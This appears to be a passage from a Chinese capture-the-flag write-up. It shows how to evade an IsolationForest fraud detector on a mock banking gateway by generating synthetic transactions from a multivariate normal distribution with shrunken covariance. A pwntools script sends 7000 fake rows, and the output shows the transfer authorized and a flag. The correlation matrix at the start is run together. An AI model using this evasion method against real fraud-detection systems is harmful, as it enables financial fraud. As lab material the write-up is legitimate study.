0.725941  ...  0.890735  0.673606  0.728218  0.788946  0.69214817f4   0.507360  0.689826  0.614247  0.725941  1.000000  ...  0.697393  0.680010  0.491486  0.552296  0.47789518f5   0.662030  0.734213  0.810812  0.710760  0.553893  ...  0.629712  0.773858  0.697300  0.762147  0.68518019f6   0.787701  0.730347  0.764020  0.718250  0.612411  ...  0.674097  0.678779  0.801436  0.745377  0.70801720f7   0.700495  0.724452  0.671756  0.661123  0.674914  ...  0.759921  0.719829  0.561439  0.846569  0.58205021f8   0.636828  0.728840  0.795659  0.786771  0.796218  ...  0.723262  0.765611  0.835049  0.709286  0.58092622f9   0.843381  0.785895  0.708344  0.725701  0.620199  ...  0.778569  0.858284  0.718543  0.907205  0.71741623f10  0.757026  0.763784  0.726032  0.851975  0.699480  ...  0.744315  0.746124  0.805886  0.761826  0.71843524f11  0.705224  0.778396  0.779770  0.789787  0.668275  ...  0.747641  0.800492  0.839851  0.810376  0.69168625f12  0.702653  0.767262  0.802256  0.782943  0.838507  ...  0.739345  0.755160  0.740916  0.690307  0.63536926f13  0.789366  0.837702  0.832103  0.729791  0.587619  ...  0.831766  0.740468  0.800123  0.813361  0.70977827f14  0.682876  0.760312  0.798318  0.660775  0.647816  ...  0.796049  0.692311  0.592889  0.618375  0.68228428f15  0.821064  0.749549  0.694812  0.890735  0.697393  ...  1.000000  0.708625  0.680482  0.817315  0.72473329f16  0.703803  0.736088  0.716734  0.673606  0.680010  ...  0.708625  1.000000  0.711181  0.745379  0.68966530f17  0.702949  0.696779  0.773410  0.728218  0.491486  ...  0.680482  0.711181  1.000000  0.773676  0.60170431f18  0.830558  0.779997  0.682263  0.788946  0.552296  ...  0.817315  0.745379  0.773676  1.000000  0.70380332f19  0.794620  0.581747  0.662238  0.692148  0.477895  ...  0.724733  0.689665  0.601704  0.703803  1.00000033 34[20 rows x 20 columns]
```

可以发现 feat\_0 的均值在 350 左右，要达到 200 万就要生成大约 6000 条记录。通过相关系数矩阵发现 feat\_1 到 feat\_19 之间并非完全独立，比如说某些设备指纹特征之间存在强耦合，如果生成的特征破坏了这种协方差关系孤立森林会就会识别出异常。

由于已知数据是正常行为，我们可以假定这些数据服从多元正态分布，其概率密度函数由均值向量  和协方差矩阵  决定：

即使是符合正态分布的数据，落在 3 之外的点依然会被孤立森林认为足够稀少从而判定为异常。因此我们的解题策略是协方差收缩，引入一个收缩因子  ()，将生成的协方差矩阵设为 ，这会使得生成的点在保持特征间相关性的同时在空间上极度向均值中心  收缩。这样生成的数据都位于模型认为正常的区域，这些点的路径长度会达到最大值从而避开警报。

python

```
1import pandas as pd2import numpy as np3from pwn import *4 5df = pd.read_csv('public_ledger.csv')6context.log_level = 'debug'7# io = remote('IP', PORT)8 9# 统计学建模10mu = df.mean().values11sigma = df.cov().values12 13# 收缩因子14shrinkage_factor = 0.115# 样本总量16num_samples = 7000 17 18fake_data = np.random.multivariate_normal(mu, sigma * shrinkage_factor, num_samples)19 20gen_df = pd.DataFrame(fake_data, columns=[f'feat_{i}' for i in range(20)])21 22total_amount = gen_df['feat_0'].sum()23print(f"预估总金额 ${total_amount:.2f}")24 25io.recvuntil(b"Waiting for CSV Data Stream (End with 'EOF')...")26io.send(gen_df.to_csv(index=False).encode('utf-8'))27io.send(b"\nEOF\n")28io.interactive()
```

得到返回：

text

```
1[--- SECURE BANKING GATEWAY v4.0 ---]2Task: Transfer > $2,000,000.003Security: IsolationForest (Strict Mode)4Constraints:51. No Transaction can be classified as Anomaly (-1).62. No Replay Attacks (Public data is blacklisted).73. No Duplicate Transactions.8-------------------------------------9Waiting for CSV Data Stream (End with 'EOF')...10[-] Analyzing Statistical Distribution...11Report: Value=$2,474,525.36 | Anomalies=0/700012[SUCCESS] Transaction Authorized.13Flag: "flag{79081194-427f-4d3b-ae5d-7dce04fe5a90}"
```

### FLAG

flag

```
🚩flag{79081194-427f-4d3b-ae5d-7dce04fe5a90}
```

